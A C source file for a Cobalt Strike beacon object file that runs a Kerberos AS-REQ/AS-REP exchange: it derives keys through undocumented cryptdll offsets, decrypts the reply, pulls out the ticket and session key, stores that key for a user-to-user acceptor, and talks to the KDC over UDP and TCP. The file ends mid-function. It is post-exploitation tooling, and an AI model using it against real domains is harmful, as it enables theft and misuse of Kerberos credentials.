//dg_krb_flow.c - kerberos as-req/as-rep flow for bof


#include "beacon.h"
#include "dg_krb_flow.h"
#include "dg_api.h"
#include "dg_krb5asn1.h"


//global state for u2u acceptor

static int g_u2u_etype = 0;
static uint8_t g_u2u_key[32] = {0};
static uint32_t g_u2u_keylen = 0;


//ber/der parsing helpers

static BOOL ber_read_len(const uint8_t* buf, uint32_t cb, uint32_t* pOff, uint32_t* pLen)
{
    uint32_t off = *pOff;
    if (off >= cb) return FALSE;

    uint8_t b = buf[off++];
    if ((b & 0x80) == 0) {
        *pLen = b;
        *pOff = off;
        return (off + *pLen <= cb);
    }

    uint8_t n = b & 0x7F;
    if (n == 0 || n > 4 || off + n > cb) return FALSE;

    uint32_t v = 0;
    for (uint8_t i = 0; i < n; ++i) {
        v = (v << 8) | buf[off++];
    }
    *pLen = v;
    *pOff = off;
    return (off + *pLen <= cb);
}

static BOOL ber_peek_tlv(const uint8_t* buf, uint32_t cb, uint32_t off,
                         uint8_t* pTag, uint32_t* pHdrLen, uint32_t* pValLen)
{
    if (off >= cb) return FALSE;
    *pTag = buf[off++];

    uint32_t lenStart = off;
    uint32_t len = 0;
    if (!ber_read_len(buf, cb, &off, &len)) return FALSE;

    *pHdrLen = (off - lenStart) + 1;  // includes tag
    *pValLen = len;
    return (off + len <= cb);
}


//string helpers

static void towupper_inplace(wchar_t* s)
{
    while (*s) {
        if (*s >= L'a' && *s <= L'z') *s -= 32;
        s++;
    }
}

static void towlower_inplace(wchar_t* s)
{
    while (*s) {
        if (*s >= L'A' && *s <= L'Z') *s += 32;
        s++;
    }
}

static uint32_t wcslen_safe(const wchar_t* s)
{
    uint32_t len = 0;
    while (s && *s) { len++; s++; }
    return len;
}

static void wcscpy_safe(wchar_t* dst, uint32_t dstCap, const wchar_t* src)
{
    if (!dst || dstCap == 0) return;
    uint32_t i = 0;
    while (src && src[i] && i < dstCap - 1) {
        dst[i] = src[i];
        i++;
    }
    dst[i] = L'\0';
}

static void wcscat_safe(wchar_t* dst, uint32_t dstCap, const wchar_t* src)
{
    uint32_t dstLen = wcslen_safe(dst);
    if (dstLen >= dstCap - 1) return;
    wcscpy_safe(dst + dstLen, dstCap - dstLen, src);
}

//convert wide string to ascii (for kerberos names)
static uint32_t wcs_to_ascii(const wchar_t* w, char* out, uint32_t outCap)
{
    uint32_t i = 0;
    while (w && *w && i < outCap - 1) {
        out[i++] = (char)(*w < 128 ? *w : '?');
        w++;
    }
    out[i] = '\0';
    return i;
}


//build salt string

uint32_t DgKrbBuildSalt(
    const wchar_t* realm,
    const wchar_t* username,
    wchar_t* saltOut,
    uint32_t saltOutCap)
{
    if (!saltOut || saltOutCap < 2) return 0;
    saltOut[0] = L'\0';

    uint32_t userLen = wcslen_safe(username);
    BOOL isMachine = (userLen > 0 && username[userLen - 1] == L'$');

    //copy and uppercase realm
    wchar_t realmUp[256] = {0};
    wcscpy_safe(realmUp, 256, realm);
    towupper_inplace(realmUp);

    if (isMachine) {
        //machine account: REALM + "host" + hostname.lower + "." + realm.lower
        wchar_t host[128] = {0};
        for (uint32_t i = 0; i < userLen - 1 && i < 126; i++) {
            host[i] = username[i];
        }
        towlower_inplace(host);

        wchar_t realmLow[256] = {0};
        wcscpy_safe(realmLow, 256, realm);
        towlower_inplace(realmLow);

        wcscpy_safe(saltOut, saltOutCap, realmUp);
        wcscat_safe(saltOut, saltOutCap, L"host");
        wcscat_safe(saltOut, saltOutCap, host);
        wcscat_safe(saltOut, saltOutCap, L".");
        wcscat_safe(saltOut, saltOutCap, realmLow);
    } else {
        //user account: REALM + username.lower
        wchar_t userLow[128] = {0};
        wcscpy_safe(userLow, 128, username);
        towlower_inplace(userLow);

        wcscpy_safe(saltOut, saltOutCap, realmUp);
        wcscat_safe(saltOut, saltOutCap, userLow);
    }

    return wcslen_safe(saltOut);
}


//password-to-key derivation

BOOL DgKrbHashPassword(
    int etype,
    const wchar_t* password,
    const wchar_t* salt,
    int iterations,
    DG_BUFFER* keyOut)
{
    DgBufClear(keyOut);

    //get encryption system
    KERB_ECRYPT* pCs = NULL;
    NTSTATUS st = DgCDLocateCSystem(etype, &pCs);
    if (st < 0 || !pCs) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] HashPwd: CDLocateCSystem failed st=0x%08X", st);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] HashPwd: pCs=%p KeySize=%d", pCs, pCs->KeySize);

    //hashPassword function pointer
    //windows KERB_ECRYPT layout on x64 (from cryptdll):
    //   0: Type (4), BlockSize(4), Reserved1(4), KeySize(4)     = 16 bytes
    //  16: MetaSize(4), Reserved2(4), Reserved3(4), Reserved4(4) = 16 bytes
    //  32: AlgorithmName (8)                                     = 8 bytes
    //  40: Initialize (8)
    //  48: Encrypt (8)
    //  56: Decrypt (8)
    //  64: Finish (8)
    //  72: HashPassword (8) <-- this is what we need
    //
    //hashPassword is at byte offset 72 = 9 void* slots from start
    typedef LONG (WINAPI *PFN_HashPassword)(
        UNICODE_STRING* Password,
        UNICODE_STRING* Salt,
        int IterationCount,
        uint8_t* Output);

    //access HashPassword at byte offset 72
    uint8_t* base = (uint8_t*)pCs;
    PFN_HashPassword fnHash = *(PFN_HashPassword*)(base + 72);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] HashPwd: fnHash=%p", fnHash);

    if (!fnHash) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] HashPwd: fnHash is NULL");
        return FALSE;
    }

    //build UNICODE_STRING for password
    UNICODE_STRING pwdStr = {0};
    pwdStr.Buffer = (PWSTR)password;
    pwdStr.Length = (USHORT)(wcslen_safe(password) * sizeof(wchar_t));
    pwdStr.MaximumLength = pwdStr.Length;

    //build UNICODE_STRING for salt
    UNICODE_STRING saltStr = {0};
    saltStr.Buffer = (PWSTR)salt;
    saltStr.Length = (USHORT)(wcslen_safe(salt) * sizeof(wchar_t));
    saltStr.MaximumLength = saltStr.Length;

    //get key size from structure at byte offset 12 (KeySize field)
    uint32_t keySize = *(uint32_t*)(base + 12);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] HashPwd: keySize=%d iters=%d", keySize, iterations);

    DgBufInit(keyOut, keySize);
    DgBufResize(keyOut, keySize);

    //hash the password
    st = fnHash(&pwdStr, &saltStr, iterations, keyOut->data);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] HashPwd: fnHash returned 0x%08X", st);

    if (st < 0) {
        DgBufClear(keyOut);
        return FALSE;
    }

    return TRUE;
}


//kerberos encryption

BOOL DgKrbEncrypt(
    int etype,
    KERB_KEY_USAGE keyUsage,
    const DG_BUFFER* key,
    const DG_BUFFER* plain,
    DG_BUFFER* cipher)
{
    DgBufClear(cipher);

    KERB_ECRYPT* pCs = NULL;
    NTSTATUS st = DgCDLocateCSystem(etype, &pCs);
    if (st < 0 || !pCs) return FALSE;

    //get key size from structure at byte offset 12
    uint8_t* base = (uint8_t*)pCs;
    uint32_t keySize = *(uint32_t*)(base + 12);
    if ((int)key->length != (int)keySize) return FALSE;

    //function pointers at correct byte offsets:
    //  40: Initialize
    //  48: Encrypt
    //  56: Decrypt
    //  64: Finish
    typedef LONG (WINAPI *PFN_Initialize)(const uint8_t* Key, int KeySize, uint32_t KeyUsage, void** Context);
    typedef LONG (WINAPI *PFN_Encrypt)(void* Context, uint8_t* Input, int InputSize, uint8_t* Output, int* OutputSize);
    typedef LONG (WINAPI *PFN_Finish)(void** Context);

    PFN_Initialize fnInit = *(PFN_Initialize*)(base + 40);
    PFN_Encrypt fnEncrypt = *(PFN_Encrypt*)(base + 48);
    PFN_Finish fnFinish = *(PFN_Finish*)(base + 64);

    if (!fnInit || !fnEncrypt || !fnFinish) return FALSE;

    void* ctx = NULL;
    st = fnInit(key->data, key->length, (uint32_t)keyUsage, &ctx);
    if (st < 0 || !ctx) return FALSE;

    //output size = input + metadata (HeaderSize is at offset 16)
    uint32_t headerSize = *(uint32_t*)(base + 16);
    int outSize = (int)plain->length + (int)headerSize + 32;  //conservative estimate
    DgBufInit(cipher, outSize);
    DgBufResize(cipher, outSize);

    st = fnEncrypt(ctx, plain->data, (int)plain->length, cipher->data, &outSize);
    fnFinish(&ctx);

    if (st < 0 || outSize <= 0) {
        DgBufClear(cipher);
        return FALSE;
    }

    cipher->length = (uint32_t)outSize;
    return TRUE;
}


//kerberos decryption

BOOL DgKrbDecrypt(
    int etype,
    KERB_KEY_USAGE keyUsage,
    const DG_BUFFER* key,
    const DG_BUFFER* cipher,
    DG_BUFFER* plain)
{
    DgBufClear(plain);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbDecrypt: etype=%d ku=%d keyLen=%d cipherLen=%d",
        etype, (int)keyUsage, key->length, cipher->length);

    KERB_ECRYPT* pCs = NULL;
    NTSTATUS st = DgCDLocateCSystem(etype, &pCs);
    if (st < 0 || !pCs) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbDecrypt: CDLocate failed st=0x%08X pCs=%p", st, pCs);
        return FALSE;
    }

    //get key size from structure at byte offset 12
    uint8_t* base = (uint8_t*)pCs;
    uint32_t keySize = *(uint32_t*)(base + 12);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbDecrypt: expected keySize=%d actual=%d", keySize, key->length);
    if ((int)key->length != (int)keySize) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbDecrypt: key size mismatch!");
        return FALSE;
    }

    //function pointers at correct byte offsets:
    //  40: Initialize
    //  48: Encrypt
    //  56: Decrypt
    //  64: Finish
    typedef LONG (WINAPI *PFN_Initialize)(const uint8_t* Key, int KeySize, uint32_t KeyUsage, void** Context);
    typedef LONG (WINAPI *PFN_Decrypt)(void* Context, uint8_t* Input, int InputSize, uint8_t* Output, int* OutputSize);
    typedef LONG (WINAPI *PFN_Finish)(void** Context);

    PFN_Initialize fnInit = *(PFN_Initialize*)(base + 40);
    PFN_Decrypt fnDecrypt = *(PFN_Decrypt*)(base + 56);
    PFN_Finish fnFinish = *(PFN_Finish*)(base + 64);

    if (!fnInit || !fnDecrypt || !fnFinish) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbDecrypt: null fn ptrs init=%p dec=%p fin=%p", fnInit, fnDecrypt, fnFinish);
        return FALSE;
    }

    void* ctx = NULL;
    st = fnInit(key->data, key->length, (uint32_t)keyUsage, &ctx);
    if (st < 0 || !ctx) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbDecrypt: fnInit failed st=0x%08X ctx=%p", st, ctx);
        return FALSE;
    }

    //output size = input + metadata space
    int outSize = (int)cipher->length + 64;
    DgBufInit(plain, outSize);
    DgBufResize(plain, outSize);

    st = fnDecrypt(ctx, cipher->data, (int)cipher->length, plain->data, &outSize);
    fnFinish(&ctx);

    if (st < 0 || outSize <= 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbDecrypt: fnDecrypt failed st=0x%08X outSize=%d", st, outSize);
        DgBufClear(plain);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KrbDecrypt: success outLen=%d", outSize);
    plain->length = (uint32_t)outSize;
    return TRUE;
}


//parse as-rep: extract ticket and enc-part

BOOL DgKrbPeelAsRep(
    const DG_BUFFER* asrepDer,
    DG_BUFFER* ticketDer,
    int* encEtype,
    DG_BUFFER* encCipher)
{
    DgBufClear(ticketDer);
    DgBufClear(encCipher);
    *encEtype = 0;

    if (!asrepDer || asrepDer->length < 10) return FALSE;
    if (asrepDer->data[0] != 0x6B) return FALSE;  //aS-REP Application tag

    const uint8_t* b = asrepDer->data;
    uint32_t n = asrepDer->length;

    //skip outer APPLICATION tag
    uint8_t tApp; uint32_t hApp, vApp;
    if (!ber_peek_tlv(b, n, 0, &tApp, &hApp, &vApp) || tApp != 0x6B) return FALSE;

    //inner SEQUENCE
    uint32_t inner = hApp;
    uint8_t tSeq; uint32_t hSeq, vSeq;
    if (!ber_peek_tlv(b, n, inner, &tSeq, &hSeq, &vSeq) || tSeq != 0x30) return FALSE;

    uint32_t cur = inner + hSeq;
    uint32_t end = cur + vSeq;

    BOOL gotTicket = FALSE;
    BOOL gotEnc = FALSE;

    while (cur < end) {
        uint8_t ct; uint32_t ch, cv;
        if (!ber_peek_tlv(b, n, cur, &ct, &ch, &cv)) break;

        if (ct == 0xA5) {  // ticket [5]
            uint32_t tkInner = cur + ch;
            uint8_t tTk; uint32_t hTk, vTk;
            if (ber_peek_tlv(b, n, tkInner, &tTk, &hTk, &vTk)) {
                DgBufInit(ticketDer, hTk + vTk);
                DgBufAppend(ticketDer, b + tkInner, hTk + vTk);
                gotTicket = TRUE;
            }
        }
        else if (ct == 0xA6) {  // enc-part [6] EncryptedData
            uint32_t edInner = cur + ch;
            uint8_t tED; uint32_t hED, vED;
            if (!ber_peek_tlv(b, n, edInner, &tED, &hED, &vED) || tED != 0x30) {
                cur += ch + cv;
                continue;
            }

            uint32_t ec = edInner + hED;
            uint32_t ee = ec + vED;

            while (ec < ee) {
                uint8_t et; uint32_t eh, ev;
                if (!ber_peek_tlv(b, n, ec, &et, &eh, &ev)) break;

                if (et == 0xA0) {  // etype [0]
                    uint8_t tInt; uint32_t hInt, vInt;
                    if (ber_peek_tlv(b, n, ec + eh, &tInt, &hInt, &vInt) &&
                        tInt == 0x02 && vInt > 0 && vInt <= 4)
                    {
                        int v = 0;
                        uint32_t p = ec + eh + hInt;
                        for (uint32_t i = 0; i < vInt; ++i) v = (v << 8) | b[p + i];
                        *encEtype = v;
                    }
                }
                else if (et == 0xA2) {  // cipher [2]
                    uint8_t t04; uint32_t h04, v04;
                    if (ber_peek_tlv(b, n, ec + eh, &t04, &h04, &v04) && t04 == 0x04) {
                        DgBufInit(encCipher, v04);
                        DgBufAppend(encCipher, b + ec + eh + h04, v04);
                    }
                }

                ec += eh + ev;
            }

            gotEnc = (*encEtype != 0 && encCipher->length > 0);
        }

        cur += ch + cv;
    }

    return gotTicket && gotEnc;
}


//extract session key from encasreppart

BOOL DgKrbExtractSessionKey(
    const DG_BUFFER* encPartPlain,
    int* sessEtype,
    DG_BUFFER* sessKey)
{
    *sessEtype = 0;
    DgBufClear(sessKey);

    if (!encPartPlain || encPartPlain->length < 10) return FALSE;

    const uint8_t* pb = encPartPlain->data;
    uint32_t pn = encPartPlain->length;

    //encASRepPart ::= [APPLICATION 25] SEQUENCE
    uint8_t t79; uint32_t h79, v79;
    if (!ber_peek_tlv(pb, pn, 0, &t79, &h79, &v79) || t79 != 0x79) return FALSE;

    uint32_t appInner = h79;
    uint8_t t30; uint32_t h30, v30;
    if (!ber_peek_tlv(pb, pn, appInner, &t30, &h30, &v30) || t30 != 0x30) return FALSE;

    uint32_t cur = appInner + h30;
    uint32_t end = cur + v30;

    while (cur < end) {
        uint8_t ct; uint32_t ch, cv;
        if (!ber_peek_tlv(pb, pn, cur, &ct, &ch, &cv)) break;

        if (ct == 0xA0) {  // key [0]
            uint32_t keyInner = cur + ch;
            uint8_t ktSeq; uint32_t khSeq, kvSeq;
            if (!ber_peek_tlv(pb, pn, keyInner, &ktSeq, &khSeq, &kvSeq) || ktSeq != 0x30) {
                cur += ch + cv;
                continue;
            }

            uint32_t kc = keyInner + khSeq;
            uint32_t ke = kc + kvSeq;

            while (kc < ke) {
                uint8_t kt; uint32_t kh, kv;
                if (!ber_peek_tlv(pb, pn, kc, &kt, &kh, &kv)) break;

                if (kt == 0xA0) {  // keytype
                    uint8_t tInt; uint32_t hInt, vInt;
                    if (ber_peek_tlv(pb, pn, kc + kh, &tInt, &hInt, &vInt) &&
                        tInt == 0x02 && vInt > 0 && vInt <= 4)
                    {
                        int v = 0;
                        uint32_t p = kc + kh + hInt;
                        for (uint32_t i = 0; i < vInt; ++i) v = (v << 8) | pb[p + i];
                        *sessEtype = v;
                    }
                }
                else if (kt == 0xA1) {  // keyvalue
                    uint8_t t04; uint32_t h04, v04;
                    if (ber_peek_tlv(pb, pn, kc + kh, &t04, &h04, &v04) && t04 == 0x04) {
                        DgBufInit(sessKey, v04);
                        DgBufAppend(sessKey, pb + kc + kh + h04, v04);
                    }
                }

                kc += kh + kv;
            }
        }

        cur += ch + cv;
    }

    return (*sessEtype != 0 && sessKey->length > 0);
}


//process as-rep

BOOL DgKrbProcessAsRep(
    const DG_BUFFER* asrepDer,
    const wchar_t* password,
    const wchar_t* salt,
    AS_REP_OUTPUT* output)
{
    MSVCRT$memset(output, 0, sizeof(AS_REP_OUTPUT));

    //1 Extract ticket and enc-part
    DG_BUFFER ticketDer = {0};
    DG_BUFFER encCipher = {0};
    int encEtype = 0;

    if (!DgKrbPeelAsRep(asrepDer, &ticketDer, &encEtype, &encCipher)) {
        return FALSE;
    }

    //2 Derive LTK
    int iters = (encEtype == 17 || encEtype == 18) ? 4096 : 0;

    DG_BUFFER ltk = {0};
    if (!DgKrbHashPassword(encEtype, password, salt, iters, &ltk)) {
        DgBufFree(&ticketDer);
        DgBufFree(&encCipher);
        return FALSE;
    }

    //3 Decrypt enc-part (keyUsage 3 = AsRepEncryptedPart)
    DG_BUFFER plain = {0};
    if (!DgKrbDecrypt(encEtype, KU_AsRepEncryptedPart, &ltk, &encCipher, &plain)) {
        DgBufFree(&ticketDer);
        DgBufFree(&encCipher);
        DgBufFree(&ltk);
        return FALSE;
    }

    DgBufFree(&encCipher);
    DgBufFree(&ltk);

    //4 Extract session key
    int sessEtype = 0;
    DG_BUFFER sessKey = {0};
    if (!DgKrbExtractSessionKey(&plain, &sessEtype, &sessKey)) {
        DgBufFree(&ticketDer);
        DgBufFree(&plain);
        return FALSE;
    }

    //5 Store for U2U acceptor
    DgKrbSetU2UAcceptorKey(sessEtype, sessKey.data, sessKey.length);

    //6 Fill output
    output->sessionEtype = sessEtype;
    DgBufCopy(&output->sessionKey, &sessKey);
    DgBufCopy(&output->ticketDer, &ticketDer);
    DgBufCopy(&output->encPartPlain, &plain);

    DgBufFree(&ticketDer);
    DgBufFree(&plain);
    DgBufFree(&sessKey);

    return TRUE;
}


//u2u acceptor key storage

void DgKrbSetU2UAcceptorKey(int etype, const uint8_t* key, uint32_t keyLen)
{
    g_u2u_etype = etype;
    if (keyLen > 32) keyLen = 32;
    MSVCRT$memcpy(g_u2u_key, key, keyLen);
    g_u2u_keylen = keyLen;
}

BOOL DgKrbGetU2UAcceptorKey(int* etype, DG_BUFFER* key)
{
    if (g_u2u_keylen == 0) return FALSE;
    *etype = g_u2u_etype;
    DgBufInit(key, g_u2u_keylen);
    DgBufAppend(key, g_u2u_key, g_u2u_keylen);
    return TRUE;
}


//cleanup functions

void DgKrbFreeAsReqResult(AS_REQ_RESULT* result)
{
    if (!result) return;
    DgBufFree(&result->rawRepDer);
    MSVCRT$memset(result, 0, sizeof(AS_REQ_RESULT));
}

void DgKrbFreeAsRepOutput(AS_REP_OUTPUT* output)
{
    if (!output) return;
    DgBufFree(&output->sessionKey);
    DgBufFree(&output->ticketDer);
    DgBufFree(&output->encPartPlain);
    MSVCRT$memset(output, 0, sizeof(AS_REP_OUTPUT));
}


//get current system time as kerb_time

static void get_current_kerb_time(ASN1generalizedtime_t* kt)
{
    SYSTEMTIME st = {0};
    g_api.pGetSystemTime(&st);
    kt->year = (uint16_t)st.wYear;
    kt->month = (uint8_t)st.wMonth;
    kt->day = (uint8_t)st.wDay;
    kt->hour = (uint8_t)st.wHour;
    kt->minute = (uint8_t)st.wMinute;
    kt->second = (uint8_t)st.wSecond;
}


//add hours to systemtime

static void add_hours_to_time(ASN1generalizedtime_t* kt, int hours)
{
    //simple addition - just add to hour and handle overflow
    int totalHours = kt->hour + hours;
    int extraDays = totalHours / 24;
    kt->hour = (uint8_t)(totalHours % 24);
    kt->day += (uint8_t)extraDays;
    //simplified - doesn't handle month/year overflow for demo
}


//resolve kdc hostname to ip

static BOOL resolve_kdc(const wchar_t* host, uint32_t* outIp)
{
    if (!host || !*host) return FALSE;
    if (!g_api.pGethostbyname) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: gethostbyname not resolved");
        return FALSE;
    }

    //convert wide string to ASCII
    char hostA[260] = {0};
    wcs_to_ascii(host, hostA, sizeof(hostA));
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: resolving '%s'", hostA);

    struct hostent* he = g_api.pGethostbyname(hostA);
    if (!he || !he->h_addr_list || !he->h_addr_list[0]) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: gethostbyname failed he=%p", he);
        return FALSE;
    }

    //get IPv4 address
    *outIp = *(uint32_t*)he->h_addr_list[0];
    return TRUE;
}


//get kdc host (from override or logonserver)

static BOOL get_kdc_host(const wchar_t* kdcOverride, wchar_t* hostOut, uint32_t hostCap)
{
    if (kdcOverride && *kdcOverride) {
        wcscpy_safe(hostOut, hostCap, kdcOverride);
        return TRUE;
    }

    //get from LOGONSERVER environment variable
    if (!g_api.pGetEnvironmentVariableW) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: GetEnvironmentVariableW not resolved");
        return FALSE;
    }

    DWORD n = g_api.pGetEnvironmentVariableW(L"LOGONSERVER", hostOut, hostCap);
    if (n > 0 && n < hostCap) {
        //strip leading backslashes
        wchar_t* p = hostOut;
        while (*p == L'\\' || *p == L'/') p++;
        if (p != hostOut) {
            MSVCRT$memmove(hostOut, p, (wcslen_safe(p) + 1) * sizeof(wchar_t));
        }
        return TRUE;
    }

    return FALSE;
}


//kdc network communication, udp

static BOOL kdc_send_udp(const DG_BUFFER* request, uint32_t kdcIp, DG_BUFFER* response)
{
    DgBufClear(response);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: checking APIs...");
    if (!g_api.pSocket) { BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: pSocket NULL"); return FALSE; }
    if (!g_api.pSend) { BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: pSend NULL"); return FALSE; }
    if (!g_api.pRecv) { BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: pRecv NULL"); return FALSE; }
    if (!g_api.pClosesocket) { BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: pClosesocket NULL"); return FALSE; }
    if (!g_api.pConnect) { BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: pConnect NULL"); return FALSE; }
    if (!g_api.pHtons) { BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: pHtons NULL"); return FALSE; }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: creating socket...");
    SOCKET s = g_api.pSocket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (s == INVALID_SOCKET) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: socket failed");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: socket=%llu", (unsigned long long)s);

    //setup destination address
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = g_api.pHtons(88);  //kerberos port
    addr.sin_addr.s_addr = kdcIp;

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: connecting...");
    //connect (for UDP this just sets default destination)
    if (g_api.pConnect(s, (struct sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: connect failed");
        g_api.pClosesocket(s);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: sending %d bytes...", request->length);
    //send request
    int sent = g_api.pSend(s, (const char*)request->data, (int)request->length, 0);
    if (sent != (int)request->length) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: send failed sent=%d", sent);
        g_api.pClosesocket(s);
        return FALSE;
    }

    //set receive timeout (3 seconds)
    if (g_api.pSetsockopt) {
        DWORD timeout = 3000;
        g_api.pSetsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char*)&timeout, sizeof(timeout));
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: receiving...");
    //receive response - use heap allocation (stack is limited in BOF)
    //uDP Kerberos responses are typically small; if >4KB, KDC returns error 52
    uint32_t bufSize = 8192;
    uint8_t* buf = (uint8_t*)LocalAlloc(LMEM_FIXED, bufSize);
    if (!buf) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: LocalAlloc failed");
        g_api.pClosesocket(s);
        return FALSE;
    }

    int rd = g_api.pRecv(s, (char*)buf, (int)bufSize, 0);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] UDP: recv returned %d", rd);
    g_api.pClosesocket(s);

    if (rd <= 0) {
        LocalFree(buf);
        return FALSE;
    }

    DgBufInit(response, rd);
    DgBufAppend(response, buf, rd);
    LocalFree(buf);
    return TRUE;
}


//kdc network communication - tcp

static BOOL kdc_send_tcp(const DG_BUFFER* request, uint32_t kdcIp, DG_BUFFER* response)
{
    DgBufClear(response);
    if (!g_api.pSocket || !g_api.pSend || !g_api.pRecv || !g_api.pClosesocket) {
        return FALSE;
    }

    SOCKET s = g_api.pSocket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) {
        return FALSE;
    }

    //setup destination address
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = g_api.pHtons(88);  //kerberos port
    addr.sin_addr.s_addr = kdcIp;

    //connect
    if (g_api.pConnect(s, (struct sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
        g_api.pClosesocket(s);
        return FALSE;
    }

    //build framed request: 4-byte length (big-endian) + data
    uint8_t lenBuf[4];
    lenBuf[0] = (uint8_t)((request->length >> 24) & 0xFF);
    lenBuf[1] = (uint8_t)((request->length >> 16) & 0xFF);
    lenBuf[2] = (uint8_t)((request->length >> 8) & 0xFF);
    lenBuf[3] = (uint8_t)(request->length & 0xFF);

    //send length prefix
    if (g_api.pSend(s, (const char*)lenBuf, 4, 0) != 4) {
        g_api.pClosesocket(s);
        return FALSE;
    }

    //send request data
    int totalSent = 0;
    while (totalSent < (int)request->length) {
        int n = g_api.pSend(s, (const char*)request->data + totalSent,
                           (int)request->length - totalSent, 0);
        if (n <= 0) {
            g_api.pClosesocket(s);
            return FALSE;
        }
        totalSent += n;
    }

    //receive 4-byte length prefix
    uint8_t lhdr[4];
    int got = 0;
    while (got < 4) {
        int r = g_api.pRecv(s, (char*)lhdr + got, 4 - got, 0);
        if (r <= 0) {
            g_api.pClosesocket(s);
            return FALSE;
        }
        got += r;
    }

    uint32_t respLen = ((uint32_t)lhdr[0] << 24) | ((uint32_t)lhdr[1] << 16) |
                       ((uint32_t)lhdr[2] << 8) | (uint32_t)lhdr[3];

    if (respLen == 0 || respLen > 32 * 1024 * 1024) {
        g_api.pClosesocket(s);
        return FALSE;
    }

    //receive response body
    DgBufInit(response, respLen);
    DgBufResize(response, respLen);

    uint32_t rcv = 0;
    while (rcv < respLen) {
        int r = g_api.pRecv(s, (char*)response->data + rcv, (int)(respLen - rcv), 0);
        if (r <= 0) {
            g_api.pClosesocket(s);
            DgBufFree(response);
            return FALSE;
        }
        rcv += r;
    }

    g_api.pClosesocket(s);
    return TRUE;
}


//kdc network communication - public api

BOOL DgKdcSendRequest(
    const DG_BUFFER* request,
    const wchar_t* kdcHost,
    DG_BUFFER* response)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: DgKdcSendRequest enter");
    DgBufClear(response);
    if (!request || request->length == 0) return FALSE;

    //get KDC host
    wchar_t host[260] = {0};
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: getting host...");
    if (!get_kdc_host(kdcHost, host, 260)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: no host available");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: host=%S", host);

    //resolve hostname
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: resolving...");
    uint32_t kdcIp = 0;
    if (!resolve_kdc(host, &kdcIp)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: resolve failed for %S", host);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: resolved IP=0x%08X", kdcIp);

    //try UDP first
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: trying UDP...");
    if (kdc_send_udp(request, kdcIp, response)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: UDP success, len=%d", response->length);
        return TRUE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: UDP failed, trying TCP...");

    //fallback to TCP
    BOOL tcpOk = kdc_send_tcp(request, kdcIp, response);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] KDC: TCP result=%d len=%d", tcpOk, response->length);
    return tcpOk;
}

BOOL DgKdcSendRequestTcp(
    const DG_BUFFER* request,
    const wchar_t* kdcHost,
    DG_BUFFER* response)
{
    DgBufClear(response);
    if (!request || request->length == 0) return FALSE;

    //get KDC host
    wchar_t host[260] = {0};
    if (!get_kdc_host(kdcHost, host, 260)) {
        return FALSE;
    }

    //resolve hostname
    uint32_t kdcIp = 0;
    if (!resolve_kdc(host, &kdcIp)) {
        return FALSE;
    }

    return kdc_send_tcp(request, kdcIp, response);
}


//helper: parse krb-error error-code from raw der

static int parse_kerb_error_code(const uint8_t* buf, uint32_t len)
{
    if (!buf || len < 2) return -1;

    const uint8_t* p = buf;
    const uint8_t* end = buf + len;

    //skip [APPLICATION 30] wrapper (0x7E)
    if (*p == 0x7E) {
        uint8_t tag; uint32_t hdr, vlen;
        if (!ber_peek_tlv(p, len, 0, &tag, &hdr, &vlen)) return -1;
        p += hdr;
        end = p + vlen;
    }

    //skip SEQUENCE
    if (p < end && *p == 0x30) {
        uint8_t tag; uint32_t hdr, vlen;
